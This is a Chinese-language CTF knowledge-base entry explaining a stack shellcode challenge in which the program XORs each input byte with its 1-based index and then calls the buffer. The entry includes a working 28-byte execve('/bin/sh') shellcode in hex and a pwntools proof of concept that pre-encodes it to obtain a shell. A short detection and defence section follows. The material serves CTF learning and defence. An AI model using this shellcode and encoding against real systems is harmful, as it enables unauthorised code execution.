---
id: ctf-pwn-xor-index-encoded-shellcode-call-rdx
title: 输入逐字节异或下标 (i+1) 后 call rdx 执行栈上缓冲：发送按 b[i]^(i+1) 预编码的 shellcode 即还原可执行代码
type: scenario
domain: ctf
path: ctf/pwn
technique: xor-index-encoded-shellcode-call-rdx
tags:
- ctf
- pwn
- shellcode
- encoding
- xor
- call-rdx
- stack-execution
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1360
  verified_at: '2026-12-17T12:43:02+08:00'
  notes: 已对照原文脚本与反汇编截图核对：read 0x50、逐字节异或 (i+1)（1 起始）、lea rdx,[rbp+buf] 后 call rdx，checksec 无 canary/NX disabled/No PIE 与截图一致；28 字节 execve shellcode 与原文 hex 一致；无比赛名/题目名/URL/来源。
url: /docs/ctf/pwn/ctf-pwn-xor-index-encoded-shellcode-call-rdx/
draft: false
kb_aliases:
- 逐字节异或下标 shellcode
- xor index 编码 shellcode
- call rdx 栈上执行
- 输入编码抵消变换
- 异或下标编码
---

## 一句话结论

程序 `read(0, buf, 0x50)` 后对缓冲区逐字节做 `buf[i] ^= (i+1)`（下标从 1 开始），随后 `lea rdx,[rbp+buf]; call rdx` 直接执行缓冲——把真实 shellcode 每个字节先与自身 1-based 下标异或后发送，程序再异或一遍即还原出原始可执行 shellcode。

## 原理

- 异或是自逆变换：`(b ^ k) ^ k = b`。程序在 read 之后、call 之前循环 `buf[i] ^= i+1`（反汇编：`movzx edx,[rbp+rax+buf]; mov eax,[rbp+var_4]; add eax,1; xor edx,eax; mov [rbp+rax+buf],dl`），属于“反静态 shellcode”的混淆处理，不改变可控性。
- 变换按位置确定且逐字节可逆：攻击者只需对 shellcode 同样编码，发送 `b[i]^(i+1)`；程序处理后缓冲里就是原始 shellcode，`call rdx`（rdx=缓冲起始地址）跳过去执行。
- checksec：Partial RELRO / 无 canary / NX disabled / 无 PIE——栈可执行才能直接跑栈上 shellcode。

## 触发条件

- 栈可执行（NX 关闭，或程序显式给缓冲可执行权限）；
- 程序把输入缓冲（或其起始地址）直接作为 call/jmp 目标且没有其他校验；
- 输入变换已知且逐字节可逆（本例为异或下标；也可为 +1、-1、循环密钥等）。

## 利用步骤

1. 反编译确认循环：`buf[i] ^= (i+1)`（1 起始）。
2. 取 64 位 execve("/bin/sh") shellcode（28 字节：`48 31 c9 48 f7 e1 04 3b 48 bb 2f 62 69 6e 2f 2f 73 68 52 53 54 5f 52 57 54 5e 0f 05`）。
3. Python 逐字节编码：`enc = bytes(c ^ (i + 1) for i, c in enumerate(sc))`。
4. 发送该串；程序解码后 `call rdx` 执行，得到 shell。

## PoC

```python
from pwn import *
sc  = bytes.fromhex("4831c948f7e1043b48bb2f62696e2f2f73685253545f5257545e0f05")
enc = bytes(c ^ (i + 1) for i, c in enumerate(sc))
p = remote('host', port)
p.send(enc)
p.interactive()
```

## 变体与关联

- 同类“输入逐字节 +1 后 call eax 执行栈上数据”见 `ctf-pwn-call-eax-stack-shellcode-byte-inc1`：变换换成 `^ i`、`+ i`、`- i`、循环密钥时，只需按同样逆变换预编码。
- 相关：程序把输入缓冲首地址放进寄存器并 `call reg`；若 NX 开着则改为 ROP / mprotect 路线。

## 检测与防御

- 检测：二进制中 read 之后紧跟按索引的 xor/add 循环再 call 寄存器。
- 防御：不要对不可信输入直接取地址执行；启用 NX（DEP）；本题只是 CTF 场景的混淆。
